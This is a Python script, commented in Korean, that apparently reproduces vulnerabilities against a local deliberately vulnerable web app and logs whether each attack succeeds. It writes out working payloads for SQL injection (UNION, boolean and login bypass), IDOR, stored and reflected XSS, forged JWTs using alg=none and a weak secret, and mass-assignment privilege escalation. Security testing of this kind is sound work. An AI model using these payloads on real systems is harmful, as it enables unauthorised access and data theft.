#!/usr/bin/env python3
"""수동 재현 요청. 내 로컬 컨테이너(127.0.0.1)만 대상으로 한다. 사용: repro.py <base_url> <label>
각 항목은 공격이 성공하면 ATTACK_SUCCEEDED, 막히면 BLOCKED 로 기록한다. 마스 어사인먼트 항목은 대상의 상태를 바꾸므로 마지막에 실행한다."""
import base64, hashlib, hmac, json, re, sys, urllib.error, urllib.parse, urllib.request

base, label = sys.argv[1].rstrip("/"), sys.argv[2]
if not re.match(r"^https?://(127\.0\.0\.1|localhost)(:\d+)?$", base):
    sys.exit("로컬(127.0.0.1) 대상만 허용한다")

def req(method, path, body=None, token=None, raw=False, headers=None):
    h = {"Content-Type": "application/json", **(headers or {})}
    if token: h["Authorization"] = "Bearer " + token
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(base + path, method=method, data=data, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=10) as x:
            return x.status, x.read().decode(errors="replace"), dict(x.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), dict(e.headers)
    except Exception as e:
        return 0, str(e), {}

def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def login(u, p):
    s, t, _ = req("POST", "/api/login", {"username": u, "password": p})
    try: return json.loads(t).get("token")
    except Exception: return None
def forge(alg, secret, sub, role):
    h = b64(json.dumps({"alg": alg, "typ": "JWT"}).encode()); p = b64(json.dumps({"sub": sub, "role": role}).encode())
    sig = "" if alg == "none" else b64(hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

R = []
def rec(id_, name, ok, evidence):
    R.append({"id": id_, "name": name, "result": "ATTACK_SUCCEEDED" if ok else "BLOCKED", "evidence": evidence[:160]})
    print(f"{id_} {name}: {'ATTACK_SUCCEEDED' if ok else 'BLOCKED'}  ({evidence[:100]})", flush=True)

q = lambda path, **kw: path + "?" + urllib.parse.urlencode(kw)
# V1 SQL 인젝션
s, t, _ = req("GET", q("/api/items/search", name="' UNION SELECT 1,username,0 FROM users--"))   # 40자: 길이 검증에 걸리지 않게 짧게 만들어 바인딩 자체를 시험한다
rec("V1a", "SQL 인젝션 UNION(search): 사용자명 추출", '"alice"' in t or '"ALICE"' in t.upper() and "alice" in t, f"status={s} body={t}")
s, t, _ = req("GET", q("/api/items/search", name="' OR '1'='1"))
try: n = len(json.loads(t))
except Exception: n = 0
rec("V1d", "SQL 인젝션 불리언(search): 조건 무력화로 전체 행 반환", n >= 5, f"status={s} rows={n}")
s, t, _ = req("POST", "/api/login", {"username": "admin'--", "password": "wrong"})
rec("V1b", "SQL 인젝션 인증 우회(login)", s == 200 and "token" in t, f"status={s} body={t}")
s, t, _ = req("GET", q("/api/items/lookup", id="0 UNION SELECT id, secret_note, 0 FROM items"))
rec("V1c", "SQL 인젝션 숫자 문맥(lookup): 비공개 컬럼 추출", "내부용 원가 메모" in t, f"status={s} body={t}")
# V2 IDOR
at = login("alice", "alice-pass")
s, t, _ = req("GET", "/api/orders/2", token=at)
rec("V2", "IDOR: alice 가 bob 의 주문 조회", s == 200 and "bob" in t, f"status={s} body={t}")
# V3 XSS
payload = "<script>alert(1)</script>"
req("POST", "/api/comments", {"author": "alice", "body": payload}, token=at)
s, t, _ = req("GET", "/comments")
rec("V3a", "저장형 XSS: 스크립트가 이스케이프 없이 출력", payload in t, f"status={s} contains_raw={payload in t}")
s, t, _ = req("GET", q("/hello", name=payload))
rec("V3b", "반사형 XSS(hello)", payload in t, f"status={s} contains_raw={payload in t}")
# V4 JWT
s, t, _ = req("GET", "/api/admin/users", token=forge("none", "", "mallory", "admin"))
rec("V4a", "JWT alg=none 위조로 관리자 API 접근", s == 200, f"status={s}")
s, t, _ = req("GET", "/api/admin/users", token=forge("HS256", "secret", "mallory", "admin"))
rec("V4b", "JWT 약한 비밀(secret)로 위조한 관리자 토큰", s == 200, f"status={s}")
# V5 오류 노출
s, t, _ = req("GET", q("/api/items/lookup", id="abc"))
rec("V5", "과도한 오류 노출(스택·SQL·클래스명)", any(k in t for k in ("stack", "org.springframework", "SQL", "Exception")) and s >= 400, f"status={s} body={t}")
# V6/V8 해시 노출과 약한 해시
s, t, _ = req("GET", "/api/profile", token=at)
exposed = re.search(r'password_?hash"?\s*:\s*"([^"]+)"', t, re.I) or re.search(r'PASSWORD_HASH"\s*:\s*"([^"]+)"', t)
rec("V8", "응답에 password_hash 노출", bool(exposed), f"status={s} body={t}")
md5 = hashlib.md5(b"alice-pass").hexdigest()
rec("V6", "솔트 없는 MD5(해시 = md5(평문))", bool(exposed) and exposed.group(1) == md5, f"exposed={'yes' if exposed else 'no'} hash_prefix={(exposed.group(1)[:12] if exposed else '-')}")
# 보안 헤더
s, t, h = req("GET", "/hello")
need = ["Content-Security-Policy", "Strict-Transport-Security", "X-Content-Type-Options", "X-Frame-Options"]
lower = {k.lower() for k in h}
missing = [n for n in need if n.lower() not in lower]
rec("V9", "보안 헤더 누락(CSP, HSTS, nosniff, X-Frame-Options)", len(missing) > 0, f"missing={missing}")
# V7 마스 어사인먼트(상태를 바꾼다: 마지막)
s, t, _ = req("PUT", "/api/profile", {"displayName": "앨리스2", "role": "admin"}, token=at)
at2 = login("alice", "alice-pass")
s2, _, _ = req("GET", "/api/admin/users", token=at2)
rec("V7", "마스 어사인먼트: role=admin 주입 후 관리자 API 접근", s == 200 and s2 == 200, f"put={s} admin_api_after_relogin={s2}")
json.dump(R, open(f"results/repro_{label}.json", "w"), ensure_ascii=False, indent=1)
print("공격 성공:", sum(1 for r in R if r["result"] == "ATTACK_SUCCEEDED"), "/", len(R))
